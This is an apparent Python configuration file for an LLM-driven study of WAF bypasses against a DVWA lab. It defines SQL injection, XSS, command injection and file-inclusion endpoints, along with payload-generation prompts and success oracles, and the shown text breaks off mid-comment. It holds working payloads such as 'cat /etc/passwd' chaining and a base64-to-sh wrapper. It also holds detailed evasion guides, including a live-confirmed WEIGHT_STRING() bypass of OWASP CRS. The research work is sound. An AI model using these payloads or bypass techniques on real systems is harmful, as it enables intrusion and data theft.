"""
Single source of truth for attack categories: which DVWA endpoint they hit,
what the LLM generation prompt should emphasize, which CRS rule group is
responsible for catching them, and how to confirm (oracle) that a payload
actually worked.

Add a new category by adding one entry here -- generator.py, harness.py,
classifier.py and rule_synth.py all read from this map.
"""

import base64
import re

# ---------------------------------------------------------------------------
# Attack-side counterpart to rule_synth.py's CURRENT_RULE_SYNTH_PHASE: tags
# every payload/generation row with which version of the ATTACK setup
# (this file's prompt_hint/few_shot/obfuscation_guide text, an oracle
# function's success criteria, or generator.py's prompt-building logic)
# produced it -- so a deliberate change to the attack side gets its own
# comparable bucket in payloads.attack_phase / generations.attack_phase,
# the same way rule_synth_phase already does for the defend side, instead
# of silently blending pre- and post-change data into one number.
#
# Deliberately None right now (per explicit instruction, mirroring
# rule_synth.py's CURRENT_RULE_SYNTH_PHASE): this is a fresh study under a
# reset DB/WAF/model-list, so there's no prior attack-phase lineage to
# continue. Set this to an explicit label (e.g. "A2") only when a real,
# deliberate change is made to a category's prompt/obfuscation_guide or to
# an oracle's success criteria going forward -- generator.py reads this at
# call time, so every payload generated after that point will carry the
# new label automatically.
CURRENT_ATTACK_PHASE = None

# ---------------------------------------------------------------------------
# DVWA endpoint map (assumes security level = "low", see config.yaml)
# ---------------------------------------------------------------------------
CATEGORIES = {
    "sqli": {
        "method": "GET",
        "path": "/vulnerabilities/sqli/",
        "param": "id",
        "extra_params": {"Submit": "Submit"},
        "needs_token": False,
        "crs_rule_group": "942",  # SQLi
        "prompt_hint": (
            "SQL injection payloads targeting a MySQL backend, injected into an "
            "'id' GET parameter. Include UNION-based, boolean-blind, error-based, "
            "and WAF-evasion variants: inline comments /**/, case randomization, "
            "whitespace alternatives (%0a, %09, %0b), alternate keyword casing, "
            "and string concatenation tricks. HARD RULE: do NOT use "
            "time-based/delay techniques (SLEEP(), BENCHMARK(), heavy "
            "recursive joins, or "
            "anything that makes the query run for a long time) -- this "
            "shared lab backend has a limited worker pool and a slow query "
            "from one payload can hang the whole app for every other request "
            "in flight, not just this one. It's also useless for this "
            "pipeline specifically: success is judged by matching text in "
            "the response body, not by response timing, so a time-based "
            "payload can never register as a working exploit here anyway."
        ),
        "few_shot": [
            "1' UNION SELECT 1,2-- -",
            "1' OR '1'='1",
            "1'/**/UNION/**/SELECT/**/user(),database()-- -",
        ],
        # A structured, technique-by-technique obfuscation guide (adapted
        # from the prompting methodology in Alqhwazi et al., "LLM-Based
        # SQL Injection Attack Detection and Prevention," Future Internet
        # 2025, 17(1):8, Appendix A.2). Given a seed SQLi payload, the model
        # is asked to apply whichever of these MySQL-compatible techniques
        # actually fit that payload -- not to invent new attack logic from
        # scratch, but to obfuscate an already-working one while preserving
        # its exact logical/functional effect. Schema names are grounded to
        # DVWA's REAL query (read from vulnerabilities/sqli/source/low.php:
        # SELECT first_name, last_name FROM users WHERE user_id = '$id') so
        # any table/column substitution the model does is accurate instead
        # of guessed.
        "obfuscation_guide": (
            "Apply MySQL-compatible obfuscation techniques to the seed payload "
            "below to produce complex, obfuscated variations. Each variation "
            "must preserve the EXACT logical/functional effect of the seed -- "
            "obfuscation changes how it looks, not what it does. If a "
            "technique doesn't fit this particular payload (e.g. it has no "
            "literal characters to hex-encode, or no exact-match operator to "
            "loosen), skip that technique rather than forcing it. HARD RULE: "
            "never introduce SLEEP(), BENCHMARK(), or any construct that "
            "makes the query take a long time to run, even indirectly via "
            "one of the techniques below (e.g. don't wrap a delay function "
            "in CONCAT() or a subquery) -- this is a shared lab backend with "
            "a limited worker pool, and a single slow query can hang it for "
            "everyone, including every other request this pipeline has in "
            "flight.\n\n"
            "- Hexadecimal encoding: represent a character/string as hex via "
            "UNHEX()/HEX() or a bare 0x literal, keeping the condition "
            "equivalent. Example: 0x61 instead of 'a'.\n"
            "- String manipulation: build strings/characters via CONCAT(), "
            "ASCII(), ORD(), or CHAR(). Example: CONCAT('a','')='a'.\n"
            "- Inline comments: break up keywords/syntax with /* ... */ "
            "without changing what the query does. Example: 1=1 /*x*/ AND "
            "'a'/*y*/='a'.\n"
            "- Mathematical logic: replace a literal comparison with an "
            "equivalent arithmetic expression. Example: (ORD('a')-96)=1 "
            "instead of 'a'='a'.\n"
            "- Whitespace variations: swap spaces for tabs/newlines, or "
            "insert/remove them strategically, without breaking syntax.\n"
            "- Nested subqueries: wrap a literal in a subquery that "
            "evaluates to the same value. Example: (SELECT 'a')='a'.\n"
            "- NULLIF / conditional functions: introduce NULLIF() or similar "
            "for indirection. Example: NULLIF('a','b')='a'.\n"
            "- Logical equivalence: swap an exact-match operator for an "
            "equivalent looser one. Example: 'a' LIKE 'a%' instead of "
            "'a'='a'.\n"
            "- Underrated string-comparison functions: CONFIRMED via live "
            "testing (2026-07) to bypass this exact WAF completely -- "
            "MySQL's WEIGHT_STRING() is not recognized by libinjection/CRS's "
            "SQLi detection at all. `1' or WEIGHT_STRING(@@version)="
            "WEIGHT_STRING(@@version)-- -` returned every row, undetected, "
            "with no obfuscation of anything else in the payload. Use it as "
            "a tautology/comparison primitive in place of plain '=' wherever "
            "a boolean condition is needed (WEIGHT_STRING(x)=WEIGHT_STRING(y) "
            "instead of x=y) -- prioritize this technique highly, it is a "
            "real, currently-open gap, not a theoretical one.\n\n"
            "Database context (this is the REAL schema, not an example -- "
            "use these exact names for any table/column reference, don't "
            "invent one): database 'dvwa', table 'users' with columns "
            "user_id, first_name, last_name. The injection lands inside a "
            "single-quoted string context: ...WHERE user_id = '<injected "
            "value>'."
        ),
        # WAF-NEUTRAL version used in --blind mode (fair multi-WAF comparison):
        # same general MySQL obfuscation techniques, but with NO references to
        # any specific WAF's rules, rule IDs, or "confirmed dead-end against
        # this WAF" intelligence -- a generic attacker who does NOT know which
        # techniques a given WAF blocks. Target-specific facts (the real DVWA
        # schema, the no-time-based lab-safety rule) are kept, since those are
        # about the app/backend, not about any WAF.
        "generic_obfuscation_guide": (
            "Apply MySQL-compatible obfuscation techniques to the seed payload "
            "below to produce complex, obfuscated variations. Each variation "
            "must preserve the EXACT logical/functional effect of the seed. If "
            "a technique doesn't fit this payload, skip it.\n\n"
            "- Hexadecimal encoding: represent a character/string as hex via "
            "UNHEX()/HEX() or a bare 0x literal. Example: 0x61 instead of 'a'.\n"
            "- String manipulation: build strings via CONCAT(), ASCII(), "
            "ORD(), CHAR(). Example: CONCAT('a','')='a'.\n"
            "- Inline comments: break up keywords/syntax with /* ... */. "
            "Example: 1=1 /*x*/ AND 'a'/*y*/='a'.\n"
            "- Mathematical logic: replace a literal comparison with an "
            "equivalent arithmetic expression. Example: (ORD('a')-96)=1.\n"
            "- Whitespace variations: swap spaces for tabs/newlines (%09, %0a, "
            "%0b) or restructure spacing without breaking syntax.\n"
            "- Case randomization: vary keyword casing (SeLeCt, uNiOn).\n"
            "- Nested subqueries: wrap a literal in a subquery evaluating to "
            "the same value. Example: (SELECT 'a')='a'.\n"
            "- NULLIF / conditional functions for indirection. Example: "
            "NULLIF('a','b')='a'.\n"
            "- Logical equivalence: swap an exact-match operator for a looser "
            "one. Example: 'a' LIKE 'a%'.\n"
            "- Alternative comparison functions: try lesser-used string or "
            "collation functions in place of a plain '=' wherever a boolean "
            "condition is needed.\n\n"
            "HARD RULE: never introduce SLEEP(), BENCHMARK(), or any construct "
            "that makes the query slow -- shared lab backend, and success is "
            "judged by response-body text, not timing.\n\n"
            "Database context (REAL schema, use these exact names): database "
            "'dvwa', table 'users', columns user_id, first_name, last_name. The "
            "injection lands inside: ...WHERE user_id = '<injected value>'."
        ),
    },
    "xss": {
        "method": "GET",
        "path": "/vulnerabilities/xss_r/",
        "param": "name",
        "extra_params": {},
        "needs_token": False,
        "crs_rule_group": "941",  # XSS
        # Merged category (was xss_reflected + xss_stored, tested
        # separately before): the executable-primitive requirement is
        # IDENTICAL for reflected vs. stored delivery -- a working payload
        # for one is a working payload for the other, and CRS's 941-series
        # rules inspect ARGS the same way whether the value arrives via a
        # GET query param (reflected, xss_r) or a POST body field (stored,
        # xss_s's guestbook) -- so one shared generation prompt covers
        # both, no separate prompt/category needed. Every generated
        # payload gets fired at BOTH targets (see extra_targets below);
        # every hit is logged under this same "xss" category with no
        # column distinguishing which sink produced it, per explicit
        # instruction -- a bypass via either delivery mechanism counts as
        # a bypass for this category, full stop.
        "extra_targets": [
            {
                # Stored XSS via DVWA's guestbook (vulnerabilities/xss_s/).
                # Real sink, read from xss_s/source/low.php: mtxMessage
                # goes through mysqli_real_escape_string() only (SQL
                # escaping for the INSERT, not HTML escaping) then straight
                # into the guestbook table; xss_s/index.php re-renders
                # every guestbook entry (via dvwaGuestbook()) on every page
                # load INCLUDING the response to the very POST that
                # inserted it -- so a single POST already contains the
                # rendered result, no separate view request needed.
                # btnSign must be present or low.php's insert path
                # (`isset($_POST['btnSign'])`) never runs at all.
                "method": "POST",
                "path": "/vulnerabilities/xss_s/",
                "param": "mtxMessage",
                "extra_params": {"txtName": "waf-llm", "btnSign": "Sign Guestbook"},
                "needs_token": False,
                # This target ACCUMULATES state across requests (dvwaGuestbook()
                # renders every row, no LIMIT) -- a per-iteration reset isn't
                # enough, since dozens of payloads still get tested against the
                # same growing guestbook within one iteration. Without a reset
                # before EVERY hit, payload N's response could contain payload
                # N-1's leftover stored entry, risking the oracle misattributing
                # someone else's surviving content to payload N's own result.
                # harness.py's send_all_targets() checks this flag and calls
                # reset_guestbook() immediately before hitting this specific
                # target, so every stored-XSS test starts from a guaranteed-
                # empty guestbook -- the response reflects ONLY this payload,
                # or nothing at all if it got blocked.
                "reset_before": "guestbook",
            },
        ],
        "prompt_hint": (
            "XSS payloads that must actually execute when rendered into an "
            "HTML body context. These are tested against two different "
            "delivery mechanisms with the same underlying requirement -- a "
            "reflected context (echoed straight back into the page) and a "
            "stored context (saved server-side, then re-rendered on a "
            "later page load) -- so write payloads that work as a real, "
            "persistent HTML fragment, not something that depends on a "
            "single request/response round trip. Include tag-based, "
            "event-handler, encoded, and filter-evasion variants: mixed "
            "case tags, no-space event handlers, SVG/IMG/DETAILS vectors, "
            "HTML entity tricks, and data: URIs."
        ),
        "few_shot": [
            "<script>alert(1)</script>",
            "<img src=x onerror=alert(1)>",
            "<svg/onload=alert(1)>",
        ],
        # Real sink, read from vulnerabilities/xss_r/source/low.php: the raw
        # GET 'name' value is concatenated straight into
        # '<pre>Hello ' . $_GET['name'] . '</pre>' with ZERO escaping --
        # whatever survives the WAF lands in the HTML body verbatim.
        "obfuscation_guide": (
            "Apply HTML/JS obfuscation techniques to the seed payload below "
            "to produce variants that still ACTUALLY EXECUTE in a browser -- "
            "not just survive as text. This is the one hard rule: every "
            "variant must contain a real, unbroken execution primitive a "
            "browser would parse and run (a literal tag opener like <script, "
            "<svg, <img, <body, <iframe, <details, or a literal on*= event "
            "handler attribute, or a literal javascript: URI). Encoding the "
            "TAG NAME itself (e.g. HTML-entity-encoding 's' inside 'script') "
            "does NOT work -- no browser ever decodes entities in that "
            "position, so that only produces a broken, non-executing tag. "
            "Only obfuscate around a real primitive, never the primitive's "
            "own literal characters. Skip any technique that doesn't fit.\n\n"
            "- Alternative tag/attribute vectors: don't just rely on "
            "<script>; the same JS-execution effect works via <img "
            "src=x onerror=...>, <svg onload=...>, <body onload=...>, "
            "<details open ontoggle=...>, <iframe src=javascript:...>. "
            "Rotating vectors avoids signatures keyed on <script specifically.\n"
            "- Case variation: <ImG SrC=x OnErRoR=...>. HTML tag/attribute "
            "parsing is case-insensitive, so this preserves execution while "
            "evading case-sensitive matching.\n"
            "- Whitespace/slash substitution INSIDE the tag (not inside the "
            "primitive's name): <img/src=x/onerror=alert(1)>, a tab instead "
            "of a space between attributes.\n"
            "- Unquoted or minimally-quoted attribute values: <img src=x "
            "onerror=alert(1)> with no quotes around the handler at all.\n"
            "- HTML-entity or numeric-character encoding of the PAYLOAD'S "
            "ARGUMENT/text content (e.g. inside the alert() string, or an "
            "attribute value that isn't the handler itself) -- fine there, "
            "just never on the tag/attribute name that has to parse as HTML.\n"
            "- Alternate execution triggers: swap alert(1) for other "
            "observable side effects (e.g. alert(document.cookie)), or "
            "trigger via a different event (onfocus with autofocus, "
            "onpointerenter, onerror) to diversify without changing intent."
        ),
        # WAF-NEUTRAL version for --blind mode (see sqli's note above).
        "generic_obfuscation_guide": (
            "Apply HTML/JS obfuscation techniques to the seed payload below to "
            "produce variants that still ACTUALLY EXECUTE in a browser -- not "
            "just survive as text. Every variant must contain a real, unbroken "
            "execution primitive (a literal tag opener like <script, <svg, "
            "<img, <body, <iframe, <details, or a literal on*= event handler, "
            "or a literal javascript: URI). Encoding the tag NAME itself does "
            "NOT work (browsers never decode entities there). Only obfuscate "
            "around a real primitive. Skip techniques that don't fit.\n\n"
            "- Alternative tag/attribute vectors: <img src=x onerror=...>, "
            "<svg onload=...>, <body onload=...>, <details open ontoggle=...>, "
            "<iframe src=javascript:...>.\n"
            "- Case variation: <ImG SrC=x OnErRoR=...>.\n"
            "- Whitespace/slash substitution inside the tag: "
            "<img/src=x/onerror=alert(1)>, tabs between attributes.\n"
            "- Unquoted attribute values: <img src=x onerror=alert(1)>.\n"
            "- HTML-entity or numeric-character encoding of the ARGUMENT/text "
            "content (inside alert() or a non-handler attribute value) -- "
            "never on the tag/attribute name that must parse as HTML.\n"
            "- Alternate execution triggers: onfocus with autofocus, "
            "onpointerenter, etc.; swap alert(1) for other observable effects "
            "like alert(document.cookie)."
        ),
    },
    "cmdi": {
        "method": "POST",
        "path": "/vulnerabilities/exec/",
        "param": "ip",
        "extra_params": {"Submit": "Submit"},
        "needs_token": True,
        "crs_rule_group": "932",  # RCE
        "prompt_hint": (
            "OS command injection payloads appended to a ping 'ip' field on a "
            "Linux backend running `ping -c 4 <ip>`. Include separators "
            "(; | && $()), IFS substitution ({cat,/etc/passwd} or $IFS), "
            "quoting tricks, and encoded variants. HARD RULE: never inject "
            "anything that produces unbounded output (cat /dev/urandom, "
            "cat /dev/zero, yes, tail -f, a huge ping -c count) or that "
            "backgrounds a process / opens a listener (nc -l, anything with "
            "a trailing & that isn't fully redirected and detached). PHP's "
            "shell_exec() blocks until the shell's output pipe closes -- an "
            "infinite-output or backgrounded command means that pipe NEVER "
            "closes, which hangs that worker on this shared lab backend "
            "forever and can take the whole app down for every other "
            "request in flight. Stick to commands that run, produce bounded "
            "output, and exit (id, whoami, cat /etc/passwd, ls, pwd, etc.)."
        ),
        "few_shot": [
            "127.0.0.1; id",
            "127.0.0.1 && cat /etc/passwd",
            "127.0.0.1|whoami",
        ],
        # Real sink, read from vulnerabilities/exec/source/low.php:
        # shell_exec('ping -c 4 ' . $target) on the *nix branch -- $target
        # (the 'ip' field) is concatenated directly into an UNQUOTED shell
        # command string with zero sanitization. Backend is Linux (the DVWA
        # container), so /bin/sh or bash semantics apply.
        "obfuscation_guide": (
            "Apply shell-injection obfuscation techniques to the seed "
            "payload below, all targeting this exact unquoted sink: "
            "shell_exec('ping -c 4 ' . $ip) on Linux. Preserve the exact "
            "same command intent, just make the literal request text "
            "harder to pattern-match. CRS's strongest rule here (932160) is "
            "a keyword list matching literal shell binary names (cat, bash, "
            "nc, whoami, etc.) -- techniques that avoid that literal "
            "substring ever appearing in the raw request are the highest "
            "value here, prioritize those.\n\n"
            "CONFIRMED DEAD END (live-tested against this exact WAF, do NOT "
            "use, do NOT recommend as if it works): rule 932200 ('RCE Bypass "
            "Technique') independently catches a much broader class of "
            "evasion than 932160 does, and was empirically confirmed via "
            "live requests to still block every one of the classic tricks "
            "below despite fully evading 932160's literal keyword match. "
            "932200 fires on ANY of: (a) a quote/backtick/glob character "
            "(' \" ` * ?) sitting near a '/', (b) a '$' immediately followed "
            "by '(', '{', '[', '#', or any alphanumeric character -- which "
            "means $(...), `...`, ${VAR}, $VAR, and $9-style positional refs "
            "are ALL caught, not just the ones that look like command "
            "substitution -- or (c) a '/' followed by some non-slash "
            "characters then one of those same quote/backtick/glob "
            "characters. In practice this silently kills command "
            "substitution ($(whoami)/`whoami`), IFS substitution written as "
            "${IFS} or $IFS$9, and the quote-splitting/glob binary-name "
            "trick (c''at, ca\"\"t, /???/??t, a=c;b=at;$a$b) all at once -- "
            "confirmed live, these get a 403 every time, so do not suggest "
            "them as if they're still viable.\n\n"
            "Techniques that do NOT touch a '$' or a quote/backtick/glob "
            "near a slash, and are still worth generating:\n"
            "- Command separators: ; | && || or a literal newline, any of "
            "which chain a second command after the ping.\n"
            "- Brace expansion to avoid spaces without $IFS: "
            "{cat,/etc/passwd} runs as `cat /etc/passwd` under bash's "
            "brace-expansion-as-argv behavior -- no '$', no quote/glob "
            "characters, doesn't trip 932200.\n"
            "- Whitespace alternative: %09 (tab) in place of a literal "
            "space between arguments -- use this instead of ${IFS}, which "
            "is one of the confirmed-dead patterns above.\n"
            "- Full-command base64 encoding: echo <base64-of-the-real-"
            "command> | base64 -d | sh -- the actual malicious command "
            "becomes invisible to keyword/regex inspection of the raw "
            "request; only the generic decode-and-pipe wrapper is visible. "
            "Double-check the generated base64 blob doesn't happen to "
            "contain a '/' immediately followed by a quote/backtick/glob "
            "character (base64's alphabet includes '/', so this is possible "
            "by chance) -- if it does, that slice would still trip 932200's "
            "third branch even though the wrapper technique itself is fine.\n\n"
            "HARD RULE: whatever command the obfuscation ends up running, "
            "it must still produce bounded output and exit -- never "
            "obfuscate your way into something that streams unbounded "
            "output or backgrounds/daemonizes (this shared lab backend "
            "hangs a worker forever on either, which breaks it for every "
            "other request in flight, not just this one). Skip any "
            "technique that doesn't fit."
        ),
        # WAF-NEUTRAL version for --blind mode (see sqli's note above). Unlike
        # the CRS-aware guide, this RE-INCLUDES techniques the CRS guide marks
        # as dead (command substitution, ${IFS}, quote-splitting) -- a blind
        # attacker doesn't know a given WAF blocks them, so the LLM should try
        # them and we measure which WAF actually catches them. Only the
        # lab-safety bounded-output rule (target-specific) is kept.
        "generic_obfuscation_guide": (
            "Apply shell-injection obfuscation techniques to the seed payload "
            "below, targeting this sink: shell_exec('ping -c 4 ' . $ip) on "
            "Linux. Preserve the exact command intent, just make the literal "
            "request text harder to pattern-match. Skip techniques that don't "
            "fit.\n\n"
            "- Command separators: ; | & && || or a literal newline to chain a "
            "command after the ping.\n"
            "- Command substitution: $(cmd) or `cmd`.\n"
            "- IFS / whitespace substitution: ${IFS}, $IFS$9, or %09 (tab) in "
            "place of spaces.\n"
            "- Brace expansion: {cat,/etc/passwd} runs as `cat /etc/passwd` "
            "without spaces.\n"
            "- Quote / glob tricks: c''at, ca\"\"t, /???/??t, wildcard paths, "
            "variable-splitting (a=c;b=at;$a$b).\n"
            "- Encoding: base64-encode the command and decode-pipe it "
            "(echo <base64> | base64 -d | sh).\n"
            "- Case variation and backticks.\n\n"
            "HARD RULE: whatever runs must produce bounded output and exit -- "
            "never unbounded output (cat /dev/urandom, yes, tail -f) or "
            "backgrounding/opening a listener (nc -l, trailing &). PHP "
            "shell_exec() blocks until the output pipe closes, so those hang "
            "the shared backend. Stick to id, whoami, cat /etc/passwd, ls, pwd."
        ),
    },
    "lfi": {
        "method": "GET",
        "path": "/vulnerabilities/fi/",
        "param": "page",
        "extra_params": {},
        "needs_token": False,
        "crs_rule_group": "930",  # LFI / path traversal
        "prompt_hint": (
            "Local file inclusion payloads targeting a 'page' parameter used "
            "with PHP include(). Include path traversal, absolute-path, "
            "encoding, and stream-wrapper (php://, data://, file://) "
            "variants. Favor application-specific file targets over widely-"
            "known system files like /etc/passwd, since well-known system "
            "paths are commonly covered by static file-disclosure "
            "blacklists regardless of path obfuscation.\n\n"
            "CRITICAL OUTPUT FORMAT (found via real run data: several models "
            "were getting this wrong and it silently broke every one of "
            "their payloads): each payload must be ONLY the raw string that "
            "goes after '?page=' in the URL -- e.g. '/var/www/html/"
            "README.md' or 'php://filter/convert.base64-encode/resource="
            "...'. Anywhere you see 'include($page)' or 'include($_GET"
            "['page'])' in this prompt, that is server-side PHP source code "
            "describing WHERE your string gets used -- it is background "
            "context for you to reason about, not text to reproduce. Never "
            "output PHP syntax yourself: no 'include(', no '$_GET', no "
            "'$page', no trailing '//' comment explaining the technique. A "
            "line like \"include($_GET['page'] . 'README.md'); // absolute "
            "path\" is COMPLETELY WRONG -- that whole string would get sent "
            "as the literal value of 'page', which is not a valid file path "
            "and will never include anything. Output the bare value only."
        ),
        "few_shot": [
            "/var/www/html/README.md",
            "/var/www/html/CHANGELOG.md",
            "/var/www/html/COPYING.txt",
        ],
        # Real sink, read from vulnerabilities/fi/index.php: $file comes
        # straight from the 'page' GET param (set in source/low.php with
        # zero sanitization) and is passed directly to PHP's include() --
        # a Linux backend, standard PHP include() semantics (traversal,
        # stream wrappers, and absolute paths are all fair game).
        "obfuscation_guide": (
            "Apply path/wrapper obfuscation techniques to the seed payload "
            "below, all targeting this exact sink: include($page) with no "
            "sanitization, on Linux. Preserve the exact same target file/"
            "read intent, just make the literal request text harder to "
            "pattern-match. Skip any technique that doesn't fit -- and flag "
            "clearly if a technique depends on a non-default PHP setting "
            "(e.g. allow_url_include) that may not be enabled here.\n\n"
            "Reminder: 'include($page)' names the vulnerable server-side "
            "call so you understand the exploitation context -- your "
            "output is only the obfuscated VALUE of $page (a path/wrapper "
            "string), never the include() call itself or any PHP code "
            "around it.\n\n"
            "CONFIRMED DEAD END (verified directly against this WAF's actual "
            "rule files and this deployment's real php.ini, do NOT use, do "
            "NOT recommend any of these as if a different encoding or casing "
            "would make them work -- in each case the exact syntax the "
            "exploit NEEDS to function is the same syntax the rule matches "
            "on, so there is no obfuscation space left to work with):\n"
            "  - php://filter (any variant -- convert.base64-encode, "
            "read=string.rot13, any casing like PHP://FILTER): rule 933140 "
            "matches the literal substring 'php://filter' (also php://input, "
            "php://memory, etc.) with an inline case-insensitive flag, so "
            "casing tricks don't evade it -- and the rule applies NO decode "
            "transform beyond the single URL-decode PHP's own $_GET already "
            "does, so any encoding that hides the string from the rule "
            "equally hides it from PHP's own wrapper resolution, breaking "
            "the exploit at the same moment it 'evades' detection.\n"
            "  - data:// (this deployment DOES have allow_url_include=on, so "
            "don't assume it's disabled -- it's blocked for a syntax reason, "
            "not a config reason): a base64 data URI needs the literal "
            "';base64,' marker for PHP to decode it, but that marker also "
            "matches rule 941170 (an XSS-category rule that scans every "
            "request parameter generically, not just this category's own "
            "rules). A plain-text data URI skips that marker but then needs "
            "literal '<?php'/'?>' tags to do anything, which trips "
            "933100/933190 directly instead. Every encoding choice for this "
            "wrapper hits a different critical rule.\n"
            "  - file:// (even a purely local file:///etc/passwd with no "
            "real remote host): matches rule 931130 (RFI Off-Domain "
            "Reference) -- its exception only skips the block when the "
            "reference resolves to the current request's own Host header, "
            "which a local path never satisfies, so it fires unconditionally.\n"
            "  ALSO A CONFIRMED DEAD END, for a different reason -- targeting "
            "/etc/passwd (or /etc/shadow, /etc/hosts, proc/self/environ, or "
            "any other well-known OS/app file) AT ALL, regardless of path "
            "style: verified directly against this deployment's real audit "
            "log across 895 blocked LFI requests. Rule 930120 phrase-matches "
            "the DECODED, NORMALIZED, LOWERCASED value against "
            "lfi-os-files.data (a ~1100-line list of every well-known "
            "sensitive file across every common OS/app/webserver -- 'etc/"
            "passwd' is literally on it), and rule 932160 separately phrase-"
            "matches the same decoded value against unix-shell.data (which "
            "also lists 'etc/passwd'). Both apply BEFORE your path syntax "
            "even matters -- they match the target FILENAME itself, not the "
            "traversal style leading to it, so no amount of ../  padding, "
            "doubled slashes, or percent-encoding around the path changes "
            "the fact that the decoded string still ends in a blacklisted "
            "filename. There is no working obfuscation of the path syntax "
            "that changes this; the fix is to target a DIFFERENT file, not "
            "a differently-encoded path to the same file.\n"
            "  So: target this application's OWN files instead -- anything "
            "under DVWA's own install root (/var/www/html/, per its "
            "Dockerfile) that ISN'T a well-known cross-application path. "
            "README.md, CHANGELOG.md, and COPYING.txt (plain text/markdown, "
            "no PHP tags, so include() prints them verbatim) all work: "
            "checked directly against lfi-os-files.data, unix-shell.data, "
            "and restricted-files.data -- none of the three list them, "
            "because they're specific to this one application, not a "
            "generic 'known sensitive file' any WAF vendor's blacklist would "
            "enumerate. Reach them via an ABSOLUTE path with no '..' at all "
            "-- that also sidesteps rules 930100/930110, which fire on the "
            "literal '..' sequence regardless of target file.\n\n"
            "- Absolute path, no traversal (e.g. /var/www/html/README.md "
            "directly) -- the primary technique: avoids the blacklisted-"
            "filename rules by targeting a non-blacklisted file, AND avoids "
            "the traversal-syntax rules by not using '..' at all.\n"
            "- Traversal depth padding to reach the SAME new target from a "
            "relative starting point (e.g. ../../../../var/www/html/"
            "README.md) -- still a distinct literal string worth generating "
            "for diversity, but note this reintroduces the '..' sequence "
            "930100/930110 key on, so it's a weaker variant than the pure "
            "absolute-path technique above, not a replacement for it.\n"
            "- Traversal obfuscation on that same padded form: doubled "
            "slashes/dots (....// style) -- a real generic bypass against "
            "naive str_replace('../','') filtering elsewhere, and a "
            "distinct literal string for regex-based detection.\n"
            "- URL-encoding the traversal sequence (%2e%2e%2f for ../), or "
            "double-encoding it (%252e%252e%252f) to survive a single "
            "decode-then-inspect layer -- only relevant if using a "
            "traversal-based path to the new target; irrelevant (and "
            "unnecessary) for the absolute-path technique, which has no "
            "'../' to encode in the first place.\n"
            "- Null-byte suffix (e.g. /var/www/html/README.md%00) is a "
            "legacy technique only effective on PHP < 5.3.4 -- flag it as "
            "unreliable/likely non-functional here rather than presenting "
            "it as a real vector."
        ),
        # WAF-NEUTRAL version for --blind mode (see sqli's note above). Unlike
        # the CRS-aware guide, this RE-INCLUDES targets/wrappers the CRS guide
        # marks as dead (/etc/passwd, php://filter, data://, file://) -- a
        # blind attacker would try them; we measure which WAF catches them.
        # The output-format instruction (target-specific) is kept.
        "generic_obfuscation_guide": (
            "Apply path/wrapper obfuscation techniques to the seed payload "
            "below, targeting this sink: include($page) with no sanitization, "
            "on Linux. Preserve the target-file/read intent, just vary the "
            "literal text. Skip techniques that don't fit; flag any that "
            "depend on a non-default PHP setting (e.g. allow_url_include).\n\n"
            "OUTPUT FORMAT: each payload is ONLY the raw value that goes after "
            "'?page=' in the URL (e.g. '/etc/passwd' or 'php://filter/convert."
            "base64-encode/resource=...'). Never output PHP code (no "
            "'include(', no '$_GET', no '$page') -- 'include($page)' in this "
            "prompt is context describing WHERE your string is used, not text "
            "to reproduce.\n\n"
            "- Path traversal: ../../../etc/passwd, with varying depth.\n"
            "- Absolute paths: /etc/passwd, /etc/shadow, /proc/self/environ, "
            "or app-specific files like /var/www/html/README.md.\n"
            "- Traversal obfuscation: doubled slashes/dots (....// style).\n"
            "- URL-encoding the traversal (%2e%2e%2f for ../), or "
            "double-encoding (%252e%252e%252f) to survive a decode layer.\n"
            "- Stream wrappers: php://filter/convert.base64-encode/resource=..., "
            "php://input, data://, file://, expect://.\n"
            "- Null-byte suffix (%00) -- legacy, PHP < 5.3.4 only, flag as "
            "unreliable."
        ),
    },
}

# ---------------------------------------------------------------------------
# Ground-truth oracles: did the payload actually achieve exploitation when
# sent straight to DVWA (no WAF in front)? Used to discard invalid/junk LLM
# payloads before they ever count against the WAF's bypass rate.
# ---------------------------------------------------------------------------


# DVWA's five built-in users, first + last name values. A response that shows
# ONLY these values, in a single row, with no SQL error, is indistinguishable
# from a benign `user_id = 1..5` lookup -- which is exactly what MySQL produces
# when it TYPE-COERCES a leading-digit payload (e.g. "1' AND ...") to an integer
# WITHOUT any injection actually occurring. Requiring evidence beyond a lone
# default row is what rejects that coercion false positive.
_DVWA_DEFAULT_NAMES = {
    "admin", "Gordon", "Hack", "Pablo", "Bob",      # first names
    "Brown", "Me", "Picasso", "Smith",              # last names
}


def _sqli_oracle(payload: str, body: str) -> bool:
    """Confirms a REAL SQL injection, not a MySQL type-coercion artifact.

    The old oracle returned True whenever any user row came back ("First name"
    + "Surname" present). But a payload that merely starts with a valid user_id
    digit (e.g. `1' AND ORD(...)=97`) gets its leading `1` coerced to
    `user_id = 1` and returns the admin row even though the quote never broke
    out and no injection happened -- a false positive (~2% of SQLi bypasses;
    100% of the SQLi 'bypasses' in the deprecated single-WAF dataset). This
    version requires concrete evidence of injection:
      1. a SQL error (payload reached and broke the parser), OR
      2. more than one row returned (OR-based extraction; a benign id lookup
         returns exactly one row), OR
      3. a returned name value that is NOT one of DVWA's built-in users
         (UNION/subquery surfaced injected data -- version(), user(), a hash,
         an arbitrary UNION constant, etc.).
    A lone default-user row with no error and no injected data is treated as a
    coercion false positive and rejected.
    """
    b = body or ""
    # 1. SQL error => the injection reached the parser.
    if re.search(r"SQL syntax|mysql_fetch|Warning: mysql|SQLSTATE", b, re.I):
        return True
    names = re.findall(r"First name:\s*([^\n<]+)", b)
    surnames = re.findall(r"Surname:\s*([^\n<]+)", b)
    if not names:
        return False
    # 2. Multiple rows => OR-based data extraction.
    if len(names) >= 2:
        return True
    # 3. Single row, but carrying non-default (injected) data.
    injected = [v.strip() for v in names + surnames
                if v.strip() and v.strip() not in _DVWA_DEFAULT_NAMES]
    if injected:
        return True
    # Lone default row, no error, no injected data => coercion false positive.
    return False


_XSS_EXECUTABLE_RE = re.compile(
    r"<script[\s>]|on\w+\s*=|javascript:|<svg[\s>/]|<img[\s>/]|<iframe[\s>/]|"
    r"<body[\s>]|<details[\s>/]|<input[\s>/]",
    re.I,
)


def _xss_oracle(payload: str, body: str) -> bool:
    # Two checks, both required:
    #   1. The payload survives unescaped in the response (DVWA didn't
    #      HTML-entity-encode it away).
    #   2. What survived actually contains a real, browser-executable
    #      construct -- a literal tag opener or event-handler attribute.
    #
    # Check 1 alone is NOT enough. A payload like
    # "&#99;ript>alert(1)</&#99;ript>" survives byte-for-byte unescaped
    # (DVWA at low security doesn't touch it), so check 1 passes -- but no
    # HTML parser ever decodes entities inside a TAG NAME, so
    # "<&#99;ript>" is not "<script>" to any real browser; it would never
